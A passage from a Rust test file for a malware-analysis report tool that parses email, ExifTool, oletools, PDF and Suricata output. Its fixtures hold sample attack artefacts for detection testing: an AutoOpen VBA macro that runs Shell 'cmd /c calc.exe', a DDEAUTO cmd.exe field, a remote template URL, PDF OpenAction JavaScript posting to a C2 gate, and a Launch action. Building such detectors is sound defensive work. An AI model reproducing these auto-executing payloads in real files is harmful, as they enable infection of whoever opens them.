    assert_eq!(callouts.len(), 3);
    assert!(callouts.contains(&(CalloutLevel::Warn, "SPF did not pass: spf=fail")));
    assert!(
        !callouts
            .iter()
            .any(|(level, _)| *level == CalloutLevel::Error)
    );

    assert_eq!(rows(&report, "headers").len(), 2);
    let hops = rows(&report, "received");
    assert_eq!(hops[1]["ip"], "2001:db8::25");
    assert_eq!(hops[1]["delay"], 3);
    assert_eq!(
        rows(&report, "authentication")[1]["details"],
        "client-ip=203.0.113.7 (not permitted)"
    );
    let urls = rows(&report, "urls");
    assert_eq!(
        urls,
        [
            json!({"url": "https://pay-secure.example/collect", "host": "pay-secure.example", "parts": "1, 2"})
        ]
    );
    let attachment = &rows(&report, "attachments")[0];
    assert_eq!(
        attachment["flags"],
        "double extension, executable, filename-double-extension"
    );
    assert!(
        section(&report, "bodies")
            .blocks
            .iter()
            .any(|b| matches!(b, Block::Code { language, .. } if language == "html"))
    );

    let has = |kind: &str, value: &str| {
        report
            .indicators
            .iter()
            .any(|i| i.kind.as_str() == kind && i.value == value)
    };
    assert!(has("network.email", "billing@pay-secure.example"));
    assert!(has("network.email", "support@collect.example"));
    assert!(has("network.email", "help@collect.example"));
    assert!(has("network.url", "https://pay-secure.example/collect"));
    assert!(has("network.domain", "relay.example"));
    assert!(has("network.ipv4", "203.0.113.7"));
    assert!(has("network.ipv6", "2001:db8::25"));
    assert!(has("network.ipv4", "192.0.2.77"));
    assert!(has("hash.sha256", &"eef5".repeat(16)));
    assert!(has("file.name", "invoice.pdf.exe"));
    // Indicators are deduplicated: the domain appears in two parts but once.
    assert_eq!(
        report
            .indicators
            .iter()
            .filter(|i| i.value == "pay-secure.example")
            .count(),
        1
    );

    // Without a failed authentication check there is no verdict, and empty sections are omitted.
    let mut clean = doc;
    clean["heuristics"] =
        json!([{"id": "executable-attachment", "severity": "error", "description": "x"}]);
    clean["authentication"] =
        json!({"summary": {}, "results": [], "dkim_signatures": [], "arc_seals": 0});
    // Nullable fields as the wrapper emits them: no parsable date, attachment not written, undated hop.
    clean["date"] = json!(null);
    clean["attachments"][0]["saved_as"] = json!(null);
    clean["received"][1]["date"] = json!(null);
    clean["received"][1]["delay_seconds"] = json!(null);
    clean["bodies"] = json!([]);
    let report = filtered("email", clean);
    assert_eq!(rows(&report, "attachments")[0]["saved_as"], "not extracted");
    assert_eq!(rows(&report, "received")[1]["date"], "");
    assert!(
        !report
            .sections
            .iter()
            .any(|s| s.id == "bodies" || s.id == "urls")
    );
    assert!(report.verdict.is_none());
    assert!(!report.sections.iter().any(|s| s.id == "authentication"));
}

#[test]
fn exiftool_filter_produces_a_report() {
    // Shaped like `exiftool -json -l -G1:3:4 -a -u -ee ... --System:all` output.
    let exiftool = json!([{
        "SourceFile": "/in/k/sample.docx",
        "ExifTool:Main:ExifToolVersion": {"desc": "ExifTool Version Number", "val": 13.65},
        "ExifTool:Main:Warning": {"desc": "Warning", "val": "Truncated XML"},
        "File:Main:FileType": {"desc": "File Type", "val": "DOCX"},
        "File:Main:MIMEType": {"desc": "MIME Type", "val": "application/vnd.openxmlformats-officedocument.wordprocessingml.document"},
        "EXE:Main:OriginalFileName": {"desc": "Original File Name", "val": "dropper.exe"},
        "EXE:Main:MachineType": {"desc": "Machine Type", "num": 332, "val": "Intel 386 or later, and compatibles"},
        "IFD1:Main:ThumbnailImage": {"desc": "Thumbnail Image", "val": "(Binary data 1378 bytes, use -b option to extract)"},
        "GPS:Main:GPSLatitude": {"desc": "GPS Latitude", "num": 43.46, "val": "43 deg 27' 36.00\""},
        "GPS:Main:Copy1:GPSLatitude": {"desc": "GPS Latitude", "num": 43.47, "val": "43 deg 28' 12.00\""},
        "XML:Doc2:HeadingPairs": {"desc": "Heading Pairs", "val": ["Title", 1]},
        "XMP-dc:Doc2:Creator": {"desc": "Creator", "val": "Mallory"},
        "ZIP:Doc1:ZipFileName": {"desc": "Zip File Name", "val": "[Content_Types].xml"},
        "ZIP:Doc1:ZipCompressedSize": {"desc": "Zip Compressed Size", "val": 493},
        "ZIP:Doc1:ZipUncompressedSize": {"desc": "Zip Uncompressed Size", "val": 2176},
        "ZIP:Doc1:ZipCRC": {"desc": "Zip CRC", "val": "0x9e3cc1b1"},
        "ZIP:Doc2:Copy1:ZipFileName": {"desc": "Zip File Name", "val": "docProps/core.xml"},
        "ZIP:Doc2:Copy1:ZipUncompressedSize": {"desc": "Zip Uncompressed Size", "val": 590}
    }]);
    let report = filtered("exiftool", exiftool);
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "DOCX (application/vnd.openxmlformats-officedocument.wordprocessingml.document): \
             11 tags in 8 groups, 2 archive members, 1 warnings"
        )
    );
    let overview = section(&report, "overview");
    // ExifTool problems describe the parse: a note, not a signal.
    assert!(matches!(
        &overview.blocks[0],
        Block::Callout { level: CalloutLevel::Note, text } if text == "ExifTool warning: Truncated XML"
    ));
    let Block::Kv { pairs } = &overview.blocks[1] else {
        panic!("overview kv");
    };
    // Facts come from sub-documents too (Office properties live in ZIP members).
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Creator" && p.value == "Mallory")
    );
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Original File Name" && p.value == "dropper.exe")
    );

    let tags = rows(&report, "tags");
    assert_eq!(tags.len(), 11, "ZIP member tags go to their own table");
    assert_eq!(
        tags[0]["group"], "EXE",
        "main document first, sorted by group"
    );
    assert!(tags.contains(&json!({
        "group": "IFD1", "tag": "ThumbnailImage", "description": "Thumbnail Image",
        "value": "(Binary data 1378 bytes)", "raw": "", "document": "Main"
    })));
    assert!(
        tags.iter()
            .any(|r| r["group"] == "GPS (Copy1)" && r["raw"] == "43.47")
    );
    assert!(tags.iter().any(|r| r["tag"] == "HeadingPairs"
        && r["value"] == "Title, 1"
        && r["document"] == "Doc2"));
    assert!(
        tags.iter()
            .any(|r| r["tag"] == "MachineType" && r["raw"] == "332")
    );

    let members = rows(&report, "archive-members");
    assert_eq!(members.len(), 2);
    assert_eq!(members[0]["ZipFileName"], "[Content_Types].xml");
    assert_eq!(members[0]["ZipUncompressedSize"], 2176);
    assert_eq!(members[1]["ZipFileName"], "docProps/core.xml");
    assert_eq!(members[1]["ZipCRC"], json!(null));

    assert_eq!(report.indicators.len(), 1);
    assert_eq!(report.indicators[0].kind.as_str(), "file.name");
    assert_eq!(report.indicators[0].value, "dropper.exe");
    assert!(report.verdict.is_none());

    // Unknown file types: ExifTool exits 1 with an error tag.
    let report = filtered(
        "exiftool",
        json!([{
            "SourceFile": "/in/k/blob.bin",
            "ExifTool:Main:ExifToolVersion": {"desc": "ExifTool Version Number", "val": 13.65},
            "ExifTool:Main:Error": {"desc": "Error", "val": "Unknown file type"}
        }]),
    );
    assert_eq!(
        report.summary.as_deref(),
        Some("unknown file type: 2 tags in 1 groups, error: Unknown file type")
    );
    assert!(has_note(
        section(&report, "overview"),
        "ExifTool error: Unknown file type"
    ));
    assert!(report.indicators.is_empty());
}

#[test]
fn oletools_filter_produces_a_report() {
    // Shaped like real `oletools-report` output (dde-test.docx, a macro document and an RTF
    // with objects merged into one document to cover every section).
    let doc = json!({
        "tool": "oletools-report",
        "versions": {"oletools": "0.60.2", "olefile": "0.47", "msoffcrypto-tool": "5.4.2", "pcodedmp": "1.2.6", "pyparsing": "3.1.4"},
        "file": {"name": "dde-test.docm", "size": 11802, "sha256": "68e116a50d07db92f261c427fc20202bc991d0889b99844b117235aa8bd21548"},
        "type": {"name": "MS Word 2007+ Macro-Enabled Document", "longname": "MS Word 2007+ Macro-Enabled Document (.docm)",
                 "container": "OpenXML", "application": "MS Word", "filetype": "Word2007_DOCM", "extensions": ["docm"],
                 "content_types": [], "puid": null, "root_clsid": null, "root_clsid_name": null,
                 "may_contain_vba": true, "may_contain_xlm": false, "may_contain_ole": true},
        "encryption": {"encrypted": false, "decrypted": false, "password": null, "layers": 0,
                       "tried_passwords": ["VelvetSweatshop", "/01Hannes Ruescher/01", "123"], "error": null, "artifact": null},
        "oleid": [
            {"id": "ftype", "name": "File format", "value": "MS Word 2007+ Macro-Enabled Document (.docm)", "risk": "info", "description": ""},
            {"id": "vba", "name": "VBA Macros", "value": "Yes, suspicious", "risk": "HIGH", "description": "This file contains VBA macros. Suspicious keywords were found."},
            {"id": "ext_rels", "name": "External Relationships", "value": "1", "risk": "HIGH", "description": "External relationships found: attachedTemplate"}
        ],
        "vba": {
            "parser_type": "OpenXML", "vba_macros": true, "xlm_macros": false,
            "modules": [{"subfile": "word/vbaProject.bin", "stream_path": "VBA/NewMacros", "vba_filename": "NewMacros.bas",
                         "lines": 3, "size": 60, "sha256": "aa", "code": "Sub AutoOpen()\r\nShell \"cmd /c calc.exe\"\r\nEnd Sub"}],
            "analysis": [
                {"type": "AutoExec", "keyword": "AutoOpen", "description": "Runs when the Word document is opened"},
                {"type": "Suspicious", "keyword": "Shell", "description": "May run an executable file or a system command"},
                {"type": "IOC", "keyword": "https://198.51.100.9/stage2", "description": "URL (obfuscation: Hex)"}
            ],
            "iocs": [
                {"type": "URL", "kind": "url", "value": "https://198.51.100.9/stage2", "obfuscation": "Hex", "host": "198.51.100.9", "host_kind": "ipv4"},
                {"type": "Executable file name", "kind": "executable", "value": "calc.exe", "obfuscation": null}
            ],
            "decoded_strings": [{"type": "Hex String", "decoded": "https://198.51.100.9/stage2", "encoded": "68747470733A2F2F3139382E35312E3130302E392F737461676532", "printable": true}],
            "counts": {"macros": 1, "autoexec": 1, "suspicious": 2, "iocs": 2, "hex_strings": 1, "base64_strings": 0, "dridex_strings": 0, "vba_strings": 0},
            "xlm": [], "xlm_macrosheets": [], "stomping": false, "pcode": "Module streams:\n  VBA/NewMacros - 1178 bytes\n", "pcode_truncated": false,
            "forms": [], "form_strings": [], "deobfuscation": "full"
        },
        "mraptor": {"result": "SUSPICIOUS", "flags": "A-X", "autoexec": true, "write": false, "execute": true, "suspicious": true,
                    "matches": ["AutoOpen", "Shell"], "autoexec_match": "AutoOpen", "write_match": null, "execute_match": "Shell"},
        "dde": {"parser": "ooxml", "fields": [
            {"field": "DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\"", "is_dde": true,
             "command": "c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\"", "urls": [], "lolbin": true},
            {"field": "MACROBUTTON  Abbrechen feldname", "is_dde": false, "command": null, "urls": [], "lolbin": false}
        ]},
        "external_relationships": [
            {"part": "word/_rels/settings.xml.rels", "id": "rId1", "type": "attachedTemplate", "target": "http://203.0.113.7/templates/evil.dotm",
             "flagged_by_oleobj": true, "remote": true, "host": "203.0.113.7", "host_kind": "ipv4", "remote_template": true, "mhtml": false},
            {"part": "word/_rels/document.xml.rels", "id": "rId9", "type": "hyperlink", "target": "https://example.org/",
             "flagged_by_oleobj": true, "remote": true, "host": "example.org", "host_kind": "domain", "remote_template": false, "mhtml": false}
        ],
        "custom_ui": [],
        "ole_objects": [{"source": "word/embeddings/oleObject1.bin", "storage": "/", "clsid": "0003000C-0000-0000-C000-000000000046",
                         "clsid_desc": "OLE Package Object (may contain and run any file)"}],
        "packages": [{"source": "word/embeddings/oleObject1.bin", "stream_path": "\\x01Ole10Native", "filename": "calc.exe",
                      "src_path": "C:\\Windows\\system32\\calc.exe", "temp_path": "C:\\Users\\a\\AppData\\Local\\Temp\\calc.exe",
                      "is_link": false, "size": 31232, "sha256": "bb", "artifact": "calc.exe", "executable": true}],
        "embedded_parts": [],
        "rtf_objects": [],
        "metadata": {"ooxml_core": {"creator": "user", "created": "2017-10-23T08:20:00Z"}, "ooxml_app": {"Application": "Microsoft Office Word"}},
        "artifacts": [{"name": "calc.exe", "size": 31232, "sha256": "bb", "source": "oleobj package word/embeddings/oleObject1.bin:\\x01Ole10Native"}],
        "errors": [],
        "warnings": []
    });
    let report = filtered("oletools", doc);
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "MS Word 2007+ Macro-Enabled Document (.docm), 1 VBA module (mraptor: SUSPICIOUS), 1 DDE link, remote template, 2 external relationships, 1 embedded package"
        )
    );
    // A DDE link launching cmd.exe is a "malicious" signal; the suspicious ones are labels too.
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(
        serde_json::to_value(verdict.classification).unwrap(),
        json!("malicious")
    );
    assert_eq!(verdict.score, Some(90));
    assert_eq!(
        verdict.labels,
        [
            "dde-command-execution",
            "mraptor-suspicious",
            "dde",
            "remote-template",
            "embedded-executable"
        ]
    );
    let ttps: Vec<&str> = report.ttps.iter().map(|t| t.id.as_str()).collect();
    assert_eq!(ttps, ["T1559.002", "T1221"]);

    let indicators: Vec<(&str, &str)> = report
        .indicators
        .iter()
        .map(|i| (i.kind.as_str(), i.value.as_str()))
        .collect();
    for expected in [
        ("network.url", "https://198.51.100.9/stage2"),
        ("network.ipv4", "198.51.100.9"),
        ("file.name", "calc.exe"),
        ("network.url", "http://203.0.113.7/templates/evil.dotm"),
        ("network.ipv4", "203.0.113.7"),
        ("network.url", "https://example.org/"),
        ("network.domain", "example.org"),
        (
            "host.command_line",
            "c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\"",
        ),
    ] {
        assert!(
            indicators.contains(&expected),
            "missing indicator {expected:?}"
        );
    }
    // calc.exe comes from the olevba IOC and the package: deduplicated.
    assert_eq!(
        indicators
            .iter()
            .filter(|i| **i == ("file.name", "calc.exe"))
            .count(),
        1
    );

    let overview = section(&report, "overview");
    // Callout levels follow the verdict rule: remote templates and mraptor
    // SUSPICIOUS are suspicious triggers.
    assert!(overview.blocks.iter().any(|b| matches!(b,
        Block::Callout { level: CalloutLevel::Warn, text } if text.contains("Remote template injection"))));
    assert!(overview.blocks.iter().any(|b| matches!(b,
        Block::Callout { level: CalloutLevel::Warn, text } if text.starts_with("mraptor: SUSPICIOUS (flags A-X)"))));
    assert_eq!(rows(&report, "oleid").len(), 3);
    let modules = section(&report, "vba-modules");
    assert!(modules.blocks.iter().any(|b| matches!(b,
        Block::Code { language, text } if language == "vba" && text.contains("Shell \"cmd /c calc.exe\""))));
    assert!(rows(&report, "macro-analysis").contains(&json!(
        {"type": "Suspicious", "keyword": "Shell", "description": "May run an executable file or a system command"})));
    assert_eq!(
        rows(&report, "decoded-strings")[0]["decoded"],
        "https://198.51.100.9/stage2"
    );
    assert_eq!(rows(&report, "decoded-strings")[0]["printable"], true);
    assert_eq!(rows(&report, "dde").len(), 2);
    assert_eq!(
        rows(&report, "external-relationships")[0]["remote_template"],
        true
    );
    assert_eq!(rows(&report, "embedded-objects")[0]["filename"], "calc.exe");
    assert_eq!(rows(&report, "artifacts")[0]["name"], "calc.exe");
    section(&report, "mraptor");
    section(&report, "vba-pcode");
    section(&report, "metadata");
    for absent in [
        "rtf-objects",
        "xlm-macros",
        "vba-forms",
        "warnings",
        "oleid-decrypted",
    ] {
        assert!(
            report.sections.iter().all(|s| s.id != absent),
            "unexpected section {absent}"
        );
    }

    // A clean document with optional parts missing or null maps without a verdict.
    let clean = filtered(
        "oletools",
        json!({
            "file": {"name": "harmless-clean.docx", "size": 12594, "sha256": "9acc"},
            "type": {"longname": "MS Word 2007+ Document (.docx)", "container": "OpenXML", "application": "MS Word", "filetype": "Word2007_DOCX"},
            "encryption": {"encrypted": false},
            "vba": {"vba_macros": false, "modules": []},
            "mraptor": {"result": "No Macro"},
            "dde": null,
            "rtf_objects": null,
            "errors": [{"module": "msodde", "message": "BadOOXML: broken part"}]
        }),
    );
    assert_eq!(
        clean.summary.as_deref(),
        Some("MS Word 2007+ Document (.docx)")
    );
    assert!(clean.verdict.is_none());
    assert!(clean.ttps.is_empty() && clean.indicators.is_empty());
    let ids: Vec<&str> = clean.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview"]);
    assert!(has_note(
        section(&clean, "overview"),
        "msodde failed: BadOOXML: broken part"
    ));

    // Remote template without DDE or stomping stays "suspicious".
    let template = filtered(
        "oletools",
        json!({
            "type": {"longname": "MS Word 2007+ Document (.docx)"},
            "external_relationships": [{"part": "word/_rels/settings.xml.rels", "type": "attachedTemplate",
                                        "target": "\\\\198.51.100.4\\share\\t.dotm", "remote": true, "host": "198.51.100.4",
                                        "host_kind": "ipv4", "remote_template": true, "mhtml": false, "flagged_by_oleobj": true}]
        }),
    );
    let verdict = template.verdict.as_ref().expect("verdict");
    assert_eq!(
        serde_json::to_value(verdict.classification).unwrap(),
        json!("suspicious")
    );
    assert_eq!(verdict.labels, ["remote-template"]);
    assert_eq!(template.ttps[0].id, "T1221");
    // UNC targets yield the host but no URL indicator.
    let kinds: Vec<&str> = template
        .indicators
        .iter()
        .map(|i| i.kind.as_str())
        .collect();
    assert_eq!(kinds, ["network.ipv4"]);
}

#[test]
fn pdf_filter_produces_a_report() {
    let trig = |trigger: &str, host: &str, auto: bool| json!({"trigger": trigger, "host": host, "auto": auto});
    let keyword = |name: &str, count: u32, hex: u32| json!({"name": name, "count": count, "hexcode_count": hex});
    let output = json!({
        "tools": {"pdfid": "0.2.7", "pdfid_package": "1.1.3", "pikepdf": "10.18.4", "qpdf": "12.4.2"},
        "file": {"name": "m.pdf", "size": 4451, "sha256": "b6", "header": "%PDF-1.3", "header_offset": 0,
                 "after_eof_artifact": "after-eof.bin",
                 "after_eof_bytes": {"offset": 4246, "size": 2, "total_size": 205, "bytes_b64": "TVo="}},
        "pdfid": {
            "version": "0.2.7", "is_pdf": true, "header": "%PDF-1.3",
            "keywords": [keyword("obj", 22, 0), keyword("/JS", 3, 0), keyword("/OpenAction", 1, 1),
                         keyword("/Launch", 1, 0), keyword("/Colors > 2^24", 0, 0)],
            "names": [keyword("/OpenAction", 1, 1)], "names_total": 81,
            "eof_count": 1, "bytes_after_last_eof": 205,
            "entropy": {"total": 5.1326, "total_bytes": 4451, "inside_streams": 3.6931,
                        "inside_streams_bytes": 1004, "outside_streams": 5.0811, "outside_streams_bytes": 3447},
            "dates": [{"name": "/CreationDate", "value": "D:20261205"}]
        },
        "encryption": {"encrypted": false},
        "structure": {
            "pdf_version": "1.3", "extension_level": 0, "pages": 2, "objects": 22, "streams": 6,
            "object_streams": 0, "objects_in_object_streams": 0, "xref_streams": 0,
            "xref_entries": {"uncompressed": 22}, "images": 0, "fonts": 2, "annotations": {"Link": 2},
            "outline_items": 0, "object_types": {"Catalog": 1, "Page": 2}, "filters": {"/FlateDecode": 3},
            "filter_chains": 0, "jbig2_streams": [], "linearized": false,
            "trailer_keys": ["/ID", "/Info", "/Root", "/Size"], "has_id": true
        },
        "javascript": [{
            "id": 1, "object": "1 0 R /OpenAction", "js_stream": null,
            "triggers": [trig("OpenAction", "document catalog", true)], "auto": true, "length": 40,
            "sha256": "11", "artifact": "js-1.js", "urls": ["http://c2.example.net/gate.php"],
            "code": "this.submitForm('http://c2.example.net/gate.php');", "truncated": false
        }],
        "actions": [
            {"type": "JavaScript", "object": "1 0 R /OpenAction", "triggers": [trig("OpenAction", "document catalog", true)],
             "auto": true, "target": "JavaScript (string)"},
            {"type": "Launch", "object": "15 0 R", "triggers": [trig("AA/O", "page 1", true)], "auto": true,
             "file": "cmd.exe", "params": "/c calc.exe", "directory": "C:\\Windows", "operation": "open",
             "platforms": {"Win": {"F": "cmd.exe", "P": "/c calc.exe"}}, "new_window": true,
             "target": "cmd.exe /c calc.exe"},
            {"type": "URI", "object": "16 0 R /A", "triggers": [trig("A", "Link annotation 16 0 R on page 1", false)],
             "auto": false, "uri": "http://phish.example.com/login", "target": "http://phish.example.com/login"},
            {"type": "GoToR", "object": "17 0 R /A", "triggers": [], "auto": false,
             "file": "\\\\10.1.2.3\\share\\doc.pdf", "destination": "[ 0 /Fit ]", "target": "\\\\10.1.2.3\\share\\doc.pdf"}
        ],
        "embedded_files": [{
            "object": "10 0 R", "name": "invoice.exe", "description": "Invoice", "relationship": "Unspecified",
            "filespec": "3 0 R", "triggers": [trig("Names/EmbeddedFiles 'invoice.exe'", "document catalog", false)],
            "declared_mime": "application/octet-stream", "declared_size": 512, "size": 512, "decoded": true,
            "md5": "a2", "sha1": "b3", "sha256": "95", "mime": "application/vnd.microsoft.portable-executable",
            "magic": "PE32 executable", "executable": true, "executable_reason": "MZ header",
            "artifact": "embedded-10-invoice.exe", "created": null, "modified": null
        }],
        "forms": {
            "acroform": true,
            "fields": [{"name": "email", "type": "Tx", "value": "a@b.c", "flags": null, "object": "5 0 R", "actions": ["A"]}],
            "need_appearances": true, "sig_flags": null,
            "xfa": [{"part": "template", "object": "6 0 R", "size": 252, "md5": "x", "sha1": "y", "sha256": "z"}],
            "xfa_scripts": [{"index": 1, "content_type": "application/x-formcalc", "language": "formcalc",
                             "activity": "click", "length": 9}],
            "xfa_artifact": "xfa.xml", "xfa_size": 252
        },
        "metadata": {"docinfo": {"Title": "Invoice 4711", "Producer": "evil-gen"}, "xmp": {}},
        "uris": [
            {"uri": "http://c2.example.net/gate.php", "source": "JavaScript", "object": "1 0 R /OpenAction",
             "trigger": "script 1", "host": "c2.example.net", "host_type": "domain"},
            {"uri": "http://phish.example.com/login", "source": "URI action", "object": "16 0 R /A",
             "trigger": "A", "host": "phish.example.com", "host_type": "domain"},
            {"uri": "http://10.0.0.5/x", "source": "URI action", "object": "18 0 R /A",
             "trigger": "A", "host": "10.0.0.5", "host_type": "ipv4"}
        ],
        "warnings": ["file is damaged"],
        "errors": [],
        "heuristics": [
            {"id": "javascript_auto", "severity": "high", "title": "JavaScript runs automatically", "detail": "script 1 via OpenAction"},
            {"id": "launch", "severity": "high", "title": "Launch action", "detail": "cmd.exe /c calc.exe"},
            {"id": "embedded_executable", "severity": "high", "title": "Embedded executable", "detail": "invoice.exe (MZ header)"},
            {"id": "javascript", "severity": "medium", "title": "JavaScript present", "detail": "1 script(s)"},
            {"id": "data_after_eof", "severity": "low", "title": "Data after last %%EOF", "detail": "205 bytes"}
        ]
    });
    let report = filtered("pdf", output);
    assert!(
        section(&report, "outside-data")
            .blocks
            .iter()
            .any(|b| matches!(b, Block::Hex { offset: 4246, bytes_b64 } if bytes_b64 == "TVo="))
    );
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "PDF 1.3, 2 pages, 1 JavaScript (1 automatic), 4 actions incl. Launch, 1 embedded file (1 executable), 3 URIs, 3 high-severity findings"
        )
    );
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(
        verdict.classification,
        malbox::report::Classification::Suspicious
    );
    assert_eq!(
        verdict.labels,
        ["embedded_executable", "javascript_auto", "launch"]
    );
    assert_eq!(report.ttps.len(), 1);
    assert_eq!(report.ttps[0].id, "T1059.007");

    let ids: Vec<&str> = report.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(
        ids,
        [
            "overview",
            "keywords",
            "structure",
            "outside-data",
            "actions",
            "javascript",
            "uris",
            "embedded-files",
            "forms",
            "metadata",
            "warnings"
        ]
    );
    let callouts: Vec<(CalloutLevel, &str)> = section(&report, "overview")
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Callout { level, text } => Some((*level, text.as_str())),
            _ => None,
        })
        .collect();
    // High heuristics are suspicious, medium ones notable; low ones only
    // appear in the heuristics table.
    assert_eq!(callouts.len(), 4);
    assert_eq!(
        callouts[1],
        (CalloutLevel::Warn, "Launch action: cmd.exe /c calc.exe")
    );
    assert_eq!(callouts[3].0, CalloutLevel::Info);
    assert_eq!(rows(&report, "overview").len(), 5);

    let keywords = rows(&report, "keywords");
    assert!(keywords.contains(&json!({"keyword": "/OpenAction", "count": 1, "hexcode_count": 1})));
    let actions = rows(&report, "actions");
    assert_eq!(actions.len(), 4);
    assert_eq!(actions[1]["trigger"], "AA/O (page 1)");
    assert_eq!(actions[1]["auto"], true);
    assert_eq!(
        actions[1]["details"],
        "directory: C:\\Windows; operation: open; new window: yes"
    );
    assert!(
        section(&report, "javascript")
            .blocks
            .iter()
            .any(|b| matches!(b,
        Block::Code { language, text } if language == "javascript" && text.contains("submitForm")))
    );
    assert_eq!(rows(&report, "embedded-files")[0]["executable"], true);
    assert_eq!(rows(&report, "embedded-files")[0]["size"], 512);

    let mut indicators: Vec<(String, &str)> = report
        .indicators
        .iter()
        .map(|i| (i.kind.to_string(), i.value.as_str()))
        .collect();
    indicators.sort();
    assert_eq!(
        indicators,
        [
            ("file.name".to_string(), "cmd.exe"),
            ("file.name".to_string(), "invoice.exe"),
            ("host.command_line".to_string(), "cmd.exe /c calc.exe"),
            ("host.file_path".to_string(), "\\\\10.1.2.3\\share\\doc.pdf"),
            ("network.domain".to_string(), "c2.example.net"),
            ("network.domain".to_string(), "phish.example.com"),
            ("network.ipv4".to_string(), "10.0.0.5"),
            ("network.url".to_string(), "http://10.0.0.5/x"),
            ("network.url".to_string(), "http://c2.example.net/gate.php"),
            ("network.url".to_string(), "http://phish.example.com/login"),
        ]
    );

    // A PDF that needs a user password: pdfid ran, the structure walk did not,
    // so every pikepdf part is absent and only the encryption is known.
    let locked = filtered(
        "pdf",
        json!({
            "tools": {"pdfid": "0.2.7", "pdfid_package": "1.1.3", "pikepdf": "10.18.4", "qpdf": "12.4.2"},
            "file": {"name": "e.pdf", "size": 1065, "header": "%PDF-1.6", "header_offset": 0},
            "pdfid": {"version": "0.2.7", "is_pdf": true, "header": "%PDF-1.6",
                      "keywords": [keyword("/Encrypt", 1, 0)], "names": [], "names_total": 37,
                      "eof_count": 1, "bytes_after_last_eof": 0,
                      "entropy": {"total": 5.3, "total_bytes": 1065, "inside_streams": null,
                                  "inside_streams_bytes": 0, "outside_streams": 5.0, "outside_streams_bytes": 1065},
                      "dates": []},
            "encryption": {"encrypted": true, "user_password_empty": false, "source": "raw", "R": 4, "V": 4,
                           "P": -1028, "bits": 128, "filter": "/Standard", "stream_method": "AESV2"},
            "warnings": [],
            "errors": ["pikepdf: a user password is required; structural analysis skipped"],
            "heuristics": [{"id": "encrypted", "severity": "medium", "title": "Encrypted with a user password",
                            "detail": "content could not be decrypted; structural analysis skipped"}]
        }),
    );
    assert_eq!(
        locked.summary.as_deref(),
        Some("encrypted PDF (user password required)")
    );
    assert!(locked.verdict.is_none());
    assert!(locked.ttps.is_empty() && locked.indicators.is_empty());
    let ids: Vec<&str> = locked.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview", "keywords", "structure", "warnings"]);
    let Block::Kv { pairs } = &section(&locked, "structure").blocks[1] else {
        panic!("encryption block is a kv");
    };
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Revision (R)" && p.value == "4")
    );
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Empty user password" && p.value == "no")
    );
}

/// `(kind, value)` of every indicator of `report`.
fn indicator_pairs(report: &malbox::Report) -> Vec<(String, &str)> {
    report
        .indicators
        .iter()
        .map(|i| (i.kind.to_string(), i.value.as_str()))
        .collect()
}

/// Output shaped like `suricata-report.py` on a pcap with `alerts`.
fn suricata_doc(alerts: serde_json::Value, errors: serde_json::Value) -> serde_json::Value {
    let count = alerts.as_array().map_or(0, Vec::len);
    json!({
        "suricata_version": "8.0.9", "rules_date": "2026-12-21", "alert_count": count,
        "alerts": alerts,
        "dns": [{"rrname": "evil.example.com", "rrtype": "A", "answers": ["203.0.113.7"]}],
        "http": [
            {"hostname": "evil.example.com", "url": "/cmd", "http_method": "GET", "status": 200,
             "http_user_agent": "test"},
            {"hostname": null, "url": "/bare", "http_method": "GET", "status": null, "http_user_agent": null}
        ],
        "tls": [{"sni": "c2.example.net", "version": "TLS 1.2", "ja3": null}],
        "errors": errors
    })
}

fn suricata_alert(severity: u8, sid: u64, src: &str, dest: &str) -> serde_json::Value {
    json!({
        "ts": "2026-12-21T06:53:20.007000+0000", "signature": format!("ET TEST {sid}"),
        "signature_id": sid, "category": "Potentially Bad Traffic", "severity": severity,
        "src_ip": src, "src_port": 80, "dest_ip": dest, "dest_port": 40000,
        "proto": "TCP", "app_proto": "http"
    })
}

#[test]
fn suricata_filter_produces_a_report() {
    use malbox::report::Classification;

    // A severity-1 alert is malicious; the response-direction alert's remote
    // source address is an indicator, the sandbox's own address is not.
    let report = filtered(
        "suricata",
        suricata_doc(
            json!([
                suricata_alert(2, 2_100_498, "203.0.113.7", "192.168.122.50"),
                suricata_alert(1, 2_000_001, "192.168.122.50", "198.51.100.9"),
                suricata_alert(3, 2_000_002, "10.0.0.1", "10.0.0.2")
            ]),
            json!([]),
        ),
    );
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "3 Suricata alerts (highest severity 1), 1 DNS names, 2 HTTP requests, 1 TLS sessions"
        )
    );
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(verdict.classification, Classification::Malicious);
    assert_eq!(verdict.score, Some(80));
    let indicators = indicator_pairs(&report);
    for expected in [
        ("network.ipv4", "203.0.113.7"),
        ("network.ipv4", "198.51.100.9"),
        ("network.domain", "evil.example.com"),
        ("network.url", "http://evil.example.com/cmd"),
    ] {
        assert!(
            indicators.contains(&(expected.0.into(), expected.1)),
            "missing {expected:?} in {indicators:?}"
        );
    }
    assert_eq!(indicators.len(), 4, "{indicators:?}");
    let callouts: Vec<_> = section(&report, "suricata-overview")
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Callout { level, text } => Some((*level, text.as_str())),
            _ => None,
        })
        .collect();
    assert_eq!(
        callouts,
        [
            (
                CalloutLevel::Error,
                "Suricata alert 2000001: ET TEST 2000001"
            ),
            (
                CalloutLevel::Warn,
                "Suricata alert 2100498: ET TEST 2100498"
            )
        ]
    );
    assert_eq!(rows(&report, "suricata-alerts").len(), 3);
    assert_eq!(
        rows(&report, "suricata-alerts")[0]["dest"],
        "192.168.122.50:40000"
    );
    let http = rows(&report, "suricata-http");
    assert_eq!(http[0]["url"], "http://evil.example.com/cmd");
    assert_eq!(http[1]["url"], "/bare");
